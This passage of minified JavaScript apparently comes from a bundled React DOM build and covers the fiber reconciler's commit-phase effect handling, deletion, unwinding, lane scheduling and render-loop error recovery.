      e & 65536 ? (t.flags = e & -65537 | 128,
      t) : null;
  case 3:
      return an(),
      A(ve),
      A(ue),
      _o(),
      e = t.flags,
      e & 65536 && !(e & 128) ? (t.flags = e & -65537 | 128,
      t) : null;
  case 5:
      return jo(t),
      null;
  case 13:
      if (A($),
      e = t.memoizedState,
      e !== null && e.dehydrated !== null) {
          if (t.alternate === null)
              throw Error(y(340));
          un()
      }
      return e = t.flags,
      e & 65536 ? (t.flags = e & -65537 | 128,
      t) : null;
  case 19:
      return A($),
      null;
  case 4:
      return an(),
      null;
  case 10:
      return ko(t.type._context),
      null;
  case 22:
  case 23:
      return Do(),
      null;
  case 24:
      return null;
  default:
      return null
  }
}
var kr = !1
, oe = !1
, If = typeof WeakSet == "function" ? WeakSet : Set
, N = null;
function Gt(e, t) {
  var n = e.ref;
  if (n !== null)
      if (typeof n == "function")
          try {
              n(null)
          } catch (r) {
              B(e, t, r)
          }
      else
          n.current = null
}
function Hi(e, t, n) {
  try {
      n()
  } catch (r) {
      B(e, t, r)
  }
}
var Qu = !1;
function Rf(e, t) {
  if (Ci = Hr,
  e = ra(),
  vo(e)) {
      if ("selectionStart"in e)
          var n = {
              start: e.selectionStart,
              end: e.selectionEnd
          };
      else
          e: {
              n = (n = e.ownerDocument) && n.defaultView || window;
              var r = n.getSelection && n.getSelection();
              if (r && r.rangeCount !== 0) {
                  n = r.anchorNode;
                  var l = r.anchorOffset
                    , i = r.focusNode;
                  r = r.focusOffset;
                  try {
                      n.nodeType,
                      i.nodeType
                  } catch {
                      n = null;
                      break e
                  }
                  var o = 0
                    , u = -1
                    , s = -1
                    , d = 0
                    , v = 0
                    , h = e
                    , m = null;
                  t: for (; ; ) {
                      for (var w; h !== n || l !== 0 && h.nodeType !== 3 || (u = o + l),
                      h !== i || r !== 0 && h.nodeType !== 3 || (s = o + r),
                      h.nodeType === 3 && (o += h.nodeValue.length),
                      (w = h.firstChild) !== null; )
                          m = h,
                          h = w;
                      for (; ; ) {
                          if (h === e)
                              break t;
                          if (m === n && ++d === l && (u = o),
                          m === i && ++v === r && (s = o),
                          (w = h.nextSibling) !== null)
                              break;
                          h = m,
                          m = h.parentNode
                      }
                      h = w
                  }
                  n = u === -1 || s === -1 ? null : {
                      start: u,
                      end: s
                  }
              } else
                  n = null
          }
      n = n || {
          start: 0,
          end: 0
      }
  } else
      n = null;
  for (ji = {
      focusedElem: e,
      selectionRange: n
  },
  Hr = !1,
  N = t; N !== null; )
      if (t = N,
      e = t.child,
      (t.subtreeFlags & 1028) !== 0 && e !== null)
          e.return = t,
          N = e;
      else
          for (; N !== null; ) {
              t = N;
              try {
                  var x = t.alternate;
                  if (t.flags & 1024)
                      switch (t.tag) {
                      case 0:
                      case 11:
                      case 15:
                          break;
                      case 1:
                          if (x !== null) {
                              var S = x.memoizedProps
                                , R = x.memoizedState
                                , f = t.stateNode
                                , c = f.getSnapshotBeforeUpdate(t.elementType === t.type ? S : Ie(t.type, S), R);
                              f.__reactInternalSnapshotBeforeUpdate = c
                          }
                          break;
                      case 3:
                          var p = t.stateNode.containerInfo;
                          p.nodeType === 1 ? p.textContent = "" : p.nodeType === 9 && p.documentElement && p.removeChild(p.documentElement);
                          break;
                      case 5:
                      case 6:
                      case 4:
                      case 17:
                          break;
                      default:
                          throw Error(y(163))
                      }
              } catch (g) {
                  B(t, t.return, g)
              }
              if (e = t.sibling,
              e !== null) {
                  e.return = t.return,
                  N = e;
                  break
              }
              N = t.return
          }
  return x = Qu,
  Qu = !1,
  x
}
function Rn(e, t, n) {
  var r = t.updateQueue;
  if (r = r !== null ? r.lastEffect : null,
  r !== null) {
      var l = r = r.next;
      do {
          if ((l.tag & e) === e) {
              var i = l.destroy;
              l.destroy = void 0,
              i !== void 0 && Hi(t, n, i)
          }
          l = l.next
      } while (l !== r)
  }
}
function vl(e, t) {
  if (t = t.updateQueue,
  t = t !== null ? t.lastEffect : null,
  t !== null) {
      var n = t = t.next;
      do {
          if ((n.tag & e) === e) {
              var r = n.create;
              n.destroy = r()
          }
          n = n.next
      } while (n !== t)
  }
}
function Bi(e) {
  var t = e.ref;
  if (t !== null) {
      var n = e.stateNode;
      switch (e.tag) {
      case 5:
          e = n;
          break;
      default:
          e = n
      }
      typeof t == "function" ? t(e) : t.current = e
  }
}
function ba(e) {
  var t = e.alternate;
  t !== null && (e.alternate = null,
  ba(t)),
  e.child = null,
  e.deletions = null,
  e.sibling = null,
  e.tag === 5 && (t = e.stateNode,
  t !== null && (delete t[$e],
  delete t[Kn],
  delete t[Li],
  delete t[hf],
  delete t[vf])),
  e.stateNode = null,
  e.return = null,
  e.dependencies = null,
  e.memoizedProps = null,
  e.memoizedState = null,
  e.pendingProps = null,
  e.stateNode = null,
  e.updateQueue = null
}
function ec(e) {
  return e.tag === 5 || e.tag === 3 || e.tag === 4
}
function Ku(e) {
  e: for (; ; ) {
      for (; e.sibling === null; ) {
          if (e.return === null || ec(e.return))
              return null;
          e = e.return
      }
      for (e.sibling.return = e.return,
      e = e.sibling; e.tag !== 5 && e.tag !== 6 && e.tag !== 18; ) {
          if (e.flags & 2 || e.child === null || e.tag === 4)
              continue e;
          e.child.return = e,
          e = e.child
      }
      if (!(e.flags & 2))
          return e.stateNode
  }
}
function Wi(e, t, n) {
  var r = e.tag;
  if (r === 5 || r === 6)
      e = e.stateNode,
      t ? n.nodeType === 8 ? n.parentNode.insertBefore(e, t) : n.insertBefore(e, t) : (n.nodeType === 8 ? (t = n.parentNode,
      t.insertBefore(e, n)) : (t = n,
      t.appendChild(e)),
      n = n._reactRootContainer,
      n != null || t.onclick !== null || (t.onclick = Qr));
  else if (r !== 4 && (e = e.child,
  e !== null))
      for (Wi(e, t, n),
      e = e.sibling; e !== null; )
          Wi(e, t, n),
          e = e.sibling
}
function Qi(e, t, n) {
  var r = e.tag;
  if (r === 5 || r === 6)
      e = e.stateNode,
      t ? n.insertBefore(e, t) : n.appendChild(e);
  else if (r !== 4 && (e = e.child,
  e !== null))
      for (Qi(e, t, n),
      e = e.sibling; e !== null; )
          Qi(e, t, n),
          e = e.sibling
}
var ee = null
, Re = !1;
function et(e, t, n) {
  for (n = n.child; n !== null; )
      tc(e, t, n),
      n = n.sibling
}
function tc(e, t, n) {
  if (Ve && typeof Ve.onCommitFiberUnmount == "function")
      try {
          Ve.onCommitFiberUnmount(sl, n)
      } catch {}
  switch (n.tag) {
  case 5:
      oe || Gt(n, t);
  case 6:
      var r = ee
        , l = Re;
      ee = null,
      et(e, t, n),
      ee = r,
      Re = l,
      ee !== null && (Re ? (e = ee,
      n = n.stateNode,
      e.nodeType === 8 ? e.parentNode.removeChild(n) : e.removeChild(n)) : ee.removeChild(n.stateNode));
      break;
  case 18:
      ee !== null && (Re ? (e = ee,
      n = n.stateNode,
      e.nodeType === 8 ? Vl(e.parentNode, n) : e.nodeType === 1 && Vl(e, n),
      Vn(e)) : Vl(ee, n.stateNode));
      break;
  case 4:
      r = ee,
      l = Re,
      ee = n.stateNode.containerInfo,
      Re = !0,
      et(e, t, n),
      ee = r,
      Re = l;
      break;
  case 0:
  case 11:
  case 14:
  case 15:
      if (!oe && (r = n.updateQueue,
      r !== null && (r = r.lastEffect,
      r !== null))) {
          l = r = r.next;
          do {
              var i = l
                , o = i.destroy;
              i = i.tag,
              o !== void 0 && (i & 2 || i & 4) && Hi(n, t, o),
              l = l.next
          } while (l !== r)
      }
      et(e, t, n);
      break;
  case 1:
      if (!oe && (Gt(n, t),
      r = n.stateNode,
      typeof r.componentWillUnmount == "function"))
          try {
              r.props = n.memoizedProps,
              r.state = n.memoizedState,
              r.componentWillUnmount()
          } catch (u) {
              B(n, t, u)
          }
      et(e, t, n);
      break;
  case 21:
      et(e, t, n);
      break;
  case 22:
      n.mode & 1 ? (oe = (r = oe) || n.memoizedState !== null,
      et(e, t, n),
      oe = r) : et(e, t, n);
      break;
  default:
      et(e, t, n)
  }
}
function Xu(e) {
  var t = e.updateQueue;
  if (t !== null) {
      e.updateQueue = null;
      var n = e.stateNode;
      n === null && (n = e.stateNode = new If),
      t.forEach(function(r) {
          var l = Hf.bind(null, e, r);
          n.has(r) || (n.add(r),
          r.then(l, l))
      })
  }
}
function ze(e, t) {
  var n = t.deletions;
  if (n !== null)
      for (var r = 0; r < n.length; r++) {
          var l = n[r];
          try {
              var i = e
                , o = t
                , u = o;
              e: for (; u !== null; ) {
                  switch (u.tag) {
                  case 5:
                      ee = u.stateNode,
                      Re = !1;
                      break e;
                  case 3:
                      ee = u.stateNode.containerInfo,
                      Re = !0;
                      break e;
                  case 4:
                      ee = u.stateNode.containerInfo,
                      Re = !0;
                      break e
                  }
                  u = u.return
              }
              if (ee === null)
                  throw Error(y(160));
              tc(i, o, l),
              ee = null,
              Re = !1;
              var s = l.alternate;
              s !== null && (s.return = null),
              l.return = null
          } catch (d) {
              B(l, t, d)
          }
      }
  if (t.subtreeFlags & 12854)
      for (t = t.child; t !== null; )
          nc(t, e),
          t = t.sibling
}
function nc(e, t) {
  var n = e.alternate
    , r = e.flags;
  switch (e.tag) {
  case 0:
  case 11:
  case 14:
  case 15:
      if (ze(t, e),
      De(e),
      r & 4) {
          try {
              Rn(3, e, e.return),
              vl(3, e)
          } catch (S) {
              B(e, e.return, S)
          }
          try {
              Rn(5, e, e.return)
          } catch (S) {
              B(e, e.return, S)
          }
      }
      break;
  case 1:
      ze(t, e),
      De(e),
      r & 512 && n !== null && Gt(n, n.return);
      break;
  case 5:
      if (ze(t, e),
      De(e),
      r & 512 && n !== null && Gt(n, n.return),
      e.flags & 32) {
          var l = e.stateNode;
          try {
              An(l, "")
          } catch (S) {
              B(e, e.return, S)
          }
      }
      if (r & 4 && (l = e.stateNode,
      l != null)) {
          var i = e.memoizedProps
            , o = n !== null ? n.memoizedProps : i
            , u = e.type
            , s = e.updateQueue;
          if (e.updateQueue = null,
          s !== null)
              try {
                  u === "input" && i.type === "radio" && i.name != null && Ns(l, i),
                  hi(u, o);
                  var d = hi(u, i);
                  for (o = 0; o < s.length; o += 2) {
                      var v = s[o]
                        , h = s[o + 1];
                      v === "style" ? Ls(l, h) : v === "dangerouslySetInnerHTML" ? _s(l, h) : v === "children" ? An(l, h) : no(l, v, h, d)
                  }
                  switch (u) {
                  case "input":
                      ci(l, i);
                      break;
                  case "textarea":
                      Cs(l, i);
                      break;
                  case "select":
                      var m = l._wrapperState.wasMultiple;
                      l._wrapperState.wasMultiple = !!i.multiple;
                      var w = i.value;
                      w != null ? qt(l, !!i.multiple, w, !1) : m !== !!i.multiple && (i.defaultValue != null ? qt(l, !!i.multiple, i.defaultValue, !0) : qt(l, !!i.multiple, i.multiple ? [] : "", !1))
                  }
                  l[Kn] = i
              } catch (S) {
                  B(e, e.return, S)
              }
      }
      break;
  case 6:
      if (ze(t, e),
      De(e),
      r & 4) {
          if (e.stateNode === null)
              throw Error(y(162));
          l = e.stateNode,
          i = e.memoizedProps;
          try {
              l.nodeValue = i
          } catch (S) {
              B(e, e.return, S)
          }
      }
      break;
  case 3:
      if (ze(t, e),
      De(e),
      r & 4 && n !== null && n.memoizedState.isDehydrated)
          try {
              Vn(t.containerInfo)
          } catch (S) {
              B(e, e.return, S)
          }
      break;
  case 4:
      ze(t, e),
      De(e);
      break;
  case 13:
      ze(t, e),
      De(e),
      l = e.child,
      l.flags & 8192 && (i = l.memoizedState !== null,
      l.stateNode.isHidden = i,
      !i || l.alternate !== null && l.alternate.memoizedState !== null || (Fo = Q())),
      r & 4 && Xu(e);
      break;
  case 22:
      if (v = n !== null && n.memoizedState !== null,
      e.mode & 1 ? (oe = (d = oe) || v,
      ze(t, e),
      oe = d) : ze(t, e),
      De(e),
      r & 8192) {
          if (d = e.memoizedState !== null,
          (e.stateNode.isHidden = d) && !v && e.mode & 1)
              for (N = e,
              v = e.child; v !== null; ) {
                  for (h = N = v; N !== null; ) {
                      switch (m = N,
                      w = m.child,
                      m.tag) {
                      case 0:
                      case 11:
                      case 14:
                      case 15:
                          Rn(4, m, m.return);
                          break;
                      case 1:
                          Gt(m, m.return);
                          var x = m.stateNode;
                          if (typeof x.componentWillUnmount == "function") {
                              r = m,
                              n = m.return;
                              try {
                                  t = r,
                                  x.props = t.memoizedProps,
                                  x.state = t.memoizedState,
                                  x.componentWillUnmount()
                              } catch (S) {
                                  B(r, n, S)
                              }
                          }
                          break;
                      case 5:
                          Gt(m, m.return);
                          break;
                      case 22:
                          if (m.memoizedState !== null) {
                              Ju(h);
                              continue
                          }
                      }
                      w !== null ? (w.return = m,
                      N = w) : Ju(h)
                  }
                  v = v.sibling
              }
          e: for (v = null,
          h = e; ; ) {
              if (h.tag === 5) {
                  if (v === null) {
                      v = h;
                      try {
                          l = h.stateNode,
                          d ? (i = l.style,
                          typeof i.setProperty == "function" ? i.setProperty("display", "none", "important") : i.display = "none") : (u = h.stateNode,
                          s = h.memoizedProps.style,
                          o = s != null && s.hasOwnProperty("display") ? s.display : null,
                          u.style.display = Ps("display", o))
                      } catch (S) {
                          B(e, e.return, S)
                      }
                  }
              } else if (h.tag === 6) {
                  if (v === null)
                      try {
                          h.stateNode.nodeValue = d ? "" : h.memoizedProps
                      } catch (S) {
                          B(e, e.return, S)
                      }
              } else if ((h.tag !== 22 && h.tag !== 23 || h.memoizedState === null || h === e) && h.child !== null) {
                  h.child.return = h,
                  h = h.child;
                  continue
              }
              if (h === e)
                  break e;
              for (; h.sibling === null; ) {
                  if (h.return === null || h.return === e)
                      break e;
                  v === h && (v = null),
                  h = h.return
              }
              v === h && (v = null),
              h.sibling.return = h.return,
              h = h.sibling
          }
      }
      break;
  case 19:
      ze(t, e),
      De(e),
      r & 4 && Xu(e);
      break;
  case 21:
      break;
  default:
      ze(t, e),
      De(e)
  }
}
function De(e) {
  var t = e.flags;
  if (t & 2) {
      try {
          e: {
              for (var n = e.return; n !== null; ) {
                  if (ec(n)) {
                      var r = n;
                      break e
                  }
                  n = n.return
              }
              throw Error(y(160))
          }
          switch (r.tag) {
          case 5:
              var l = r.stateNode;
              r.flags & 32 && (An(l, ""),
              r.flags &= -33);
              var i = Ku(e);
              Qi(e, i, l);
              break;
          case 3:
          case 4:
              var o = r.stateNode.containerInfo
                , u = Ku(e);
              Wi(e, u, o);
              break;
          default:
              throw Error(y(161))
          }
      } catch (s) {
          B(e, e.return, s)
      }
      e.flags &= -3
  }
  t & 4096 && (e.flags &= -4097)
}
function Of(e, t, n) {
  N = e,
  rc(e)
}
function rc(e, t, n) {
  for (var r = (e.mode & 1) !== 0; N !== null; ) {
      var l = N
        , i = l.child;
      if (l.tag === 22 && r) {
          var o = l.memoizedState !== null || kr;
          if (!o) {
              var u = l.alternate
                , s = u !== null && u.memoizedState !== null || oe;
              u = kr;
              var d = oe;
              if (kr = o,
              (oe = s) && !d)
                  for (N = l; N !== null; )
                      o = N,
                      s = o.child,
                      o.tag === 22 && o.memoizedState !== null ? Gu(l) : s !== null ? (s.return = o,
                      N = s) : Gu(l);
              for (; i !== null; )
                  N = i,
                  rc(i),
                  i = i.sibling;
              N = l,
              kr = u,
              oe = d
          }
          Yu(e)
      } else
          l.subtreeFlags & 8772 && i !== null ? (i.return = l,
          N = i) : Yu(e)
  }
}
function Yu(e) {
  for (; N !== null; ) {
      var t = N;
      if (t.flags & 8772) {
          var n = t.alternate;
          try {
              if (t.flags & 8772)
                  switch (t.tag) {
                  case 0:
                  case 11:
                  case 15:
                      oe || vl(5, t);
                      break;
                  case 1:
                      var r = t.stateNode;
                      if (t.flags & 4 && !oe)
                          if (n === null)
                              r.componentDidMount();
                          else {
                              var l = t.elementType === t.type ? n.memoizedProps : Ie(t.type, n.memoizedProps);
                              r.componentDidUpdate(l, n.memoizedState, r.__reactInternalSnapshotBeforeUpdate)
                          }
                      var i = t.updateQueue;
                      i !== null && Iu(t, i, r);
                      break;
                  case 3:
                      var o = t.updateQueue;
                      if (o !== null) {
                          if (n = null,
                          t.child !== null)
                              switch (t.child.tag) {
                              case 5:
                                  n = t.child.stateNode;
                                  break;
                              case 1:
                                  n = t.child.stateNode
                              }
                          Iu(t, o, n)
                      }
                      break;
                  case 5:
                      var u = t.stateNode;
                      if (n === null && t.flags & 4) {
                          n = u;
                          var s = t.memoizedProps;
                          switch (t.type) {
                          case "button":
                          case "input":
                          case "select":
                          case "textarea":
                              s.autoFocus && n.focus();
                              break;
                          case "img":
                              s.src && (n.src = s.src)
                          }
                      }
                      break;
                  case 6:
                      break;
                  case 4:
                      break;
                  case 12:
                      break;
                  case 13:
                      if (t.memoizedState === null) {
                          var d = t.alternate;
                          if (d !== null) {
                              var v = d.memoizedState;
                              if (v !== null) {
                                  var h = v.dehydrated;
                                  h !== null && Vn(h)
                              }
                          }
                      }
                      break;
                  case 19:
                  case 17:
                  case 21:
                  case 22:
                  case 23:
                  case 25:
                      break;
                  default:
                      throw Error(y(163))
                  }
              oe || t.flags & 512 && Bi(t)
          } catch (m) {
              B(t, t.return, m)
          }
      }
      if (t === e) {
          N = null;
          break
      }
      if (n = t.sibling,
      n !== null) {
          n.return = t.return,
          N = n;
          break
      }
      N = t.return
  }
}
function Ju(e) {
  for (; N !== null; ) {
      var t = N;
      if (t === e) {
          N = null;
          break
      }
      var n = t.sibling;
      if (n !== null) {
          n.return = t.return,
          N = n;
          break
      }
      N = t.return
  }
}
function Gu(e) {
  for (; N !== null; ) {
      var t = N;
      try {
          switch (t.tag) {
          case 0:
          case 11:
          case 15:
              var n = t.return;
              try {
                  vl(4, t)
              } catch (s) {
                  B(t, n, s)
              }
              break;
          case 1:
              var r = t.stateNode;
              if (typeof r.componentDidMount == "function") {
                  var l = t.return;
                  try {
                      r.componentDidMount()
                  } catch (s) {
                      B(t, l, s)
                  }
              }
              var i = t.return;
              try {
                  Bi(t)
              } catch (s) {
                  B(t, i, s)
              }
              break;
          case 5:
              var o = t.return;
              try {
                  Bi(t)
              } catch (s) {
                  B(t, o, s)
              }
          }
      } catch (s) {
          B(t, t.return, s)
      }
      if (t === e) {
          N = null;
          break
      }
      var u = t.sibling;
      if (u !== null) {
          u.return = t.return,
          N = u;
          break
      }
      N = t.return
  }
}
var Mf = Math.ceil
, nl = be.ReactCurrentDispatcher
, Oo = be.ReactCurrentOwner
, Pe = be.ReactCurrentBatchConfig
, I = 0
, b = null
, X = null
, ne = 0
, we = 0
, Zt = yt(0)
, G = 0
, qn = null
, Ot = 0
, gl = 0
, Mo = 0
, On = null
, me = null
, Fo = 0
, dn = 1 / 0
, We = null
, rl = !1
, Ki = null
, ft = null
, Er = !1
, ot = null
, ll = 0
, Mn = 0
, Xi = null
, Or = -1
, Mr = 0;
function ce() {
  return I & 6 ? Q() : Or !== -1 ? Or : Or = Q()
}
function pt(e) {
  return e.mode & 1 ? I & 2 && ne !== 0 ? ne & -ne : yf.transition !== null ? (Mr === 0 && (Mr = Vs()),
  Mr) : (e = O,
  e !== 0 || (e = window.event,
  e = e === void 0 ? 16 : Ys(e.type)),
  e) : 1
}
function Fe(e, t, n, r) {
  if (50 < Mn)
      throw Mn = 0,
      Xi = null,
      Error(y(185));
  er(e, n, r),
  (!(I & 2) || e !== b) && (e === b && (!(I & 2) && (gl |= n),
  G === 4 && lt(e, ne)),
  ye(e, r),
  n === 1 && I === 0 && !(t.mode & 1) && (dn = Q() + 500,
  pl && wt()))
}
function ye(e, t) {
  var n = e.callbackNode;
  gd(e, t);
  var r = Vr(e, e === b ? ne : 0);
  if (r === 0)
      n !== null && iu(n),
      e.callbackNode = null,
      e.callbackPriority = 0;
  else if (t = r & -r,
  e.callbackPriority !== t) {
      if (n != null && iu(n),
      t === 1)
          e.tag === 0 ? gf(Zu.bind(null, e)) : pa(Zu.bind(null, e)),
          pf(function() {
              !(I & 6) && wt()
          }),
          n = null;
      else {
          switch (Hs(r)) {
          case 1:
              n = uo;
              break;
          case 4:
              n = Us;
              break;
          case 16:
              n = $r;
              break;
          case 536870912:
              n = $s;
              break;
          default:
              n = $r
          }
          n = dc(n, lc.bind(null, e))
      }
      e.callbackPriority = t,
      e.callbackNode = n
  }
}
function lc(e, t) {
  if (Or = -1,
  Mr = 0,
  I & 6)
      throw Error(y(327));
  var n = e.callbackNode;
  if (rn() && e.callbackNode !== n)
      return null;
  var r = Vr(e, e === b ? ne : 0);
  if (r === 0)
      return null;
  if (r & 30 || r & e.expiredLanes || t)
      t = il(e, r);
  else {
      t = r;
      var l = I;
      I |= 2;
      var i = oc();
      (b !== e || ne !== t) && (We = null,
      dn = Q() + 500,
      Lt(e, t));
      do
          try {
              Df();
              break
          } catch (u) {
              ic(e, u)
          }
      while (!0);
      So(),
      nl.current = i,
      I = l,
      X !== null ? t = 0 : (b = null,
      ne = 0,
      t = G)
  }
  if (t !== 0) {
      if (t === 2 && (l = xi(e),
      l !== 0 && (r = l,
      t = Yi(e, l))),
      t === 1)
          throw n = qn,
          Lt(e, 0),
          lt(e, r),
          ye(e, Q()),
          n;
      if (t === 6)
          lt(e, r);
      else {
          if (l = e.current.alternate,
          !(r & 30) && !Ff(l) && (t = il(e, r),
          t === 2 && (i = xi(e),
          i !== 0 && (r = i,
          t = Yi(e, i))),
          t === 1))
              throw n = qn,
              Lt(e, 0),
              lt(e, r),
              ye(e, Q()),
              n;
          switch (e.finishedWork = l,
          e.finishedLanes = r,
          t) {
          case 0:
          case 1:
              throw Error(y(345));
          case 2:
              Ct(e, me, We);
              break;
          case 3:
              if (lt(e, r),
              (r & 130023424) === r && (t = Fo + 500 - Q(),
              10 < t)) {
                  if (Vr(e, 0) !== 0)
                      break;
                  if (l = e.suspendedLanes,
                  (l & r) !== r) {
                      ce(),
                      e.pingedLanes |= e.suspendedLanes & l;
                      break
                  }
                  e.timeoutHandle = Pi(Ct.bind(null, e, me, We), t);
                  break
              }
              Ct(e, me, We);
              break;
          case 4:
              if (lt(e, r),
              (r & 4194240) === r)
                  break;
              for (t = e.eventTimes,
              l = -1; 0 < r; ) {
                  var o = 31 - Me(r);
                  i = 1 << o,
                  o = t[o],
                  o > l && (l = o),
                  r &= ~i
              }
              if (r = l,
              r = Q() - r,
              r = (120 > r ? 120 : 480 > r ? 480 : 1080 > r ? 1080 : 1920 > r ? 1920 : 3e3 > r ? 3e3 : 4320 > r ? 4320 : 1960 * Mf(r / 1960)) - r,
              10 < r) {
                  e.timeoutHandle = Pi(Ct.bind(null, e, me, We), r);
                  break
              }
              Ct(e, me, We);
              break;
          case 5:
              Ct(e, me, We);
              break;
          default:
              throw Error(y(329))
          }
      }
  }
  return ye(e, Q()),
  e.callbackNode === n ? lc.bind(null, e) : null
}
function Yi(e, t) {
  var n = On;
  return e.current.memoizedState.isDehydrated && (Lt(e, t).flags |= 256),
  e = il(e, t),
  e !== 2 && (t = me,
  me = n,
  t !== null && Ji(t)),
  e
}
function Ji(e) {
  me === null ? me = e : me.push.apply(me, e)
}
function Ff(e) {
  for (var t = e; ; ) {
      if (t.flags & 16384) {
          var n = t.updateQueue;
          if (n !== null && (n = n.stores,
          n !== null))
              for (var r = 0; r < n.length; r++) {
                  var l = n[r]
                    , i = l.getSnapshot;
                  l = l.value;
                  try {
                      if (!Ae(i(), l))
                          return !1
                  } catch {
                      return !1
                  }
              }
      }
      if (n = t.child,
      t.subtreeFlags & 16384 && n !== null)
          n.return = t,
          t = n;
      else {
          if (t === e)
              break;
          for (; t.sibling === null; ) {
              if (t.return === null || t.return === e)
                  return !0;
              t = t.return
          }
          t.sibling.return = t.return,
          t = t.sibling
      }
  }
  return !0
}
function lt(e, t) {
  for (t &= ~Mo,
  t &= ~gl,
  e.suspendedLanes |= t,
  e.pingedLanes &= ~t,
  e = e.expirationTimes; 0 < t; ) {
      var n = 31 - Me(t)
        , r = 1 << n;
      e[n] = -1,
      t &= ~r
  }
}
function Zu(e) {
  if (I & 6)
      throw Error(y(327));
  rn();
  var t = Vr(e, 0);
  if (!(t & 1))
      return ye(e, Q()),
      null;
  var n = il(e, t);
  if (e.tag !== 0 && n === 2) {
      var r = xi(e);
      r !== 0 && (t = r,
      n = Yi(e, r))
  }
  if (n === 1)
      throw n = qn,
      Lt(e, 0),
      lt(e, t),
      ye(e, Q()),
      n;
  if (n === 6)
      throw Error(y(345));
  return e.finishedWork = e.current.alternate,
  e.finishedLanes = t,
  Ct(e, me, We),
  ye(e, Q()),
  null
}
function Ao(e, t) {
  var n = I;
  I |= 1;
  try {
      return e(t)
  } finally {
      I = n,
      I === 0 && (dn = Q() + 500,
      pl && wt())
  }
}
function Mt(e) {
  ot !== null && ot.tag === 0 && !(I & 6) && rn();
  var t = I;
  I |= 1;
  var n = Pe.transition
    , r = O;
  try {
      if (Pe.transition = null,
      O = 1,
      e)
          return e()
  } finally {
      O = r,
      Pe.transition = n,
      I = t,
      !(I & 6) && wt()
  }
}
function Do() {
  we = Zt.current,
  A(Zt)
}
function Lt(e, t) {
  e.finishedWork = null,
  e.finishedLanes = 0;
  var n = e.timeoutHandle;
  if (n !== -1 && (e.timeoutHandle = -1,
  ff(n)),
  X !== null)
      for (n = X.return; n !== null; ) {
          var r = n;
          switch (yo(r),
          r.tag) {
          case 1:
              r = r.type.childContextTypes,
              r != null && Kr();
              break;
          case 3:
              an(),
              A(ve),
              A(ue),
              _o();
              break;
          case 5:
              jo(r);
              break;
          case 4:
              an();
              break;
          case 13:
              A($);
              break;
          case 19:
              A($);
              break;
          case 10:
              ko(r.type._context);
              break;
          case 22:
          case 23:
              Do()
          }
          n = n.return
      }
  if (b = e,
  X = e = mt(e.current, null),
  ne = we = t,
  G = 0,
  qn = null,
  Mo = gl = Ot = 0,
  me = On = null,
  _t !== null) {
      for (t = 0; t < _t.length; t++)
          if (n = _t[t],
          r = n.interleaved,
          r !== null) {
              n.interleaved = null;
              var l = r.next
                , i = n.pending;
              if (i !== null) {
                  var o = i.next;
                  i.next = l,
                  r.next = o
              }
              n.pending = r
          }
      _t = null
  }
  return e
}
function ic(e, t) {
  do {
      var n = X;
      try {
          if (So(),
          zr.current = tl,
          el) {
              for (var r = V.memoizedState; r !== null; ) {
                  var l = r.queue;
                  l !== null && (l.pending = null),
                  r = r.next
              }
              el = !1
          }
          if (Rt = 0,
          q = J = V = null,
          In = !1,
          Jn = 0,
          Oo.current = null,
          n === null || n.return === null) {
              G = 1,
              qn = t,
              X = null;
              break
          }
          e: {
              var i = e
                , o = n.return
                , u = n
                , s = t;
              if (t = ne,
              u.flags |= 32768,
              s !== null && typeof s == "object" && typeof s.then == "function") {
                  var d = s
                    , v = u
                    , h = v.tag;
                  if (!(v.mode & 1) && (h === 0 || h === 11 || h === 15)) {
                      var m = v.alternate;
                      m ? (v.updateQueue = m.updateQueue,
                      v.memoizedState = m.memoizedState,
                      v.lanes = m.lanes) : (v.updateQueue = null,
                      v.memoizedState = null)
                  }
                  var w = Du(o);
                  if (w !== null) {
                      w.flags &= -257,
                      Uu(w, o, u, i, t),
                      w.mode & 1 && Au(i, d, t),
                      t = w,
                      s = d;
                      var x = t.updateQueue;
                      if (x === null) {
                          var S = new Set;
                          S.add(s),
                          t.updateQueue = S
                      } else
                          x.add(s);
                      break e
                  } else {
                      if (!(t & 1)) {
                          Au(i, d, t),
                          Uo();
                          break e
                      }
                      s = Error(y(426))
                  }
              } else if (D && u.mode & 1) {
                  var R = Du(o);
                  if (R !== null) {
                      !(R.flags & 65536) && (R.flags |= 256),
                      Uu(R, o, u, i, t),
                      wo(cn(s, u));
                      break e
                  }
              }
              i = s = cn(s, u),
              G !== 4 && (G = 2),
              On === null ? On = [i] : On.push(i),
              i = o;
              do {
                  switch (i.tag) {
                  case 3:
                      i.flags |= 65536,
                      t &= -t,
                      i.lanes |= t;
                      var f = Ha(i, s, t);
                      zu(i, f);
                      break e;
                  case 1:
                      u = s;
                      var c = i.type
                        , p = i.stateNode;
                      if (!(i.flags & 128) && (typeof c.getDerivedStateFromError == "function" || p !== null && typeof p.componentDidCatch == "function" && (ft === null || !ft.has(p)))) {
                          i.flags |= 65536,
                          t &= -t,
                          i.lanes |= t;
                          var g = Ba(i, u, t);
                          zu(i, g);
                          break e
                      }
                  }
                  i = i.return
              } while (i !== null)
          }
          sc(n)
      } catch (E) {
          t = E,
          X === n && n !== null && (X = n = n.return);
          continue
      }
      break
  } while (!0)
}
function oc() {
  var e = nl.current;
  return nl.current = tl,
  e === null ? tl : e
}
function Uo() {
  (G === 0 || G === 3 || G === 2) && (G = 4),
  b === null || !(Ot & 268435455) && !(gl & 268435455) || lt(b, ne)
}
function il(e, t) {
  var n = I;
  I |= 2;
  var r = oc();
  (b !== e || ne !== t) && (We = null,
  Lt(e, t));
  do
      try {
          Af();
          break
      } catch (l) {
          ic(e, l)
      }
  while (!0);
  if (So(),
  I = n,
  nl.current = r,
  X !== null)
      throw Error(y(261));
  return b = null,
  ne = 0,
  G
}
function Af() {
  for (; X !== null; )
      uc(X)
}
function Df() {
  for (; X !== null && !sd(); )
      uc(X)
}
function uc(e) {
  var t = cc(e.alternate, e, we);
  e.memoizedProps = e.pendingProps,
  t === null ? sc(e) : X = t,
  Oo.current = null
}
function sc(e) {
  var t = e;
  do {
      var n = t.alternate;
      if (e = t.return,
      t.flags & 32768) {
          if (n = zf(n, t),
          n !== null) {
              n.flags &= 32767,
              X = n;
              return
          }
          if (e !== null)
              e.flags |= 32768,
              e.subtreeFlags = 0,
              e.deletions = null;
          else {
              G = 6,
              X = null;
              return
          }
      } else if (n = Tf(n, t, we),
      n !== null) {
          X = n;
          return
      }
      if (t = t.sibling,
      t !== null) {
          X = t;
          return
      }
      X = t = e
  } while (t !== null);
  G === 0 && (G = 5)
}
function Ct(e, t, n) {
  var r = O
    , l = Pe.transition;
  try {
      Pe.transition = null,
      O = 1,
      Uf(e, t, n, r)
  } finally {
      Pe.transition = l,
      O = r
  }
  return null
}
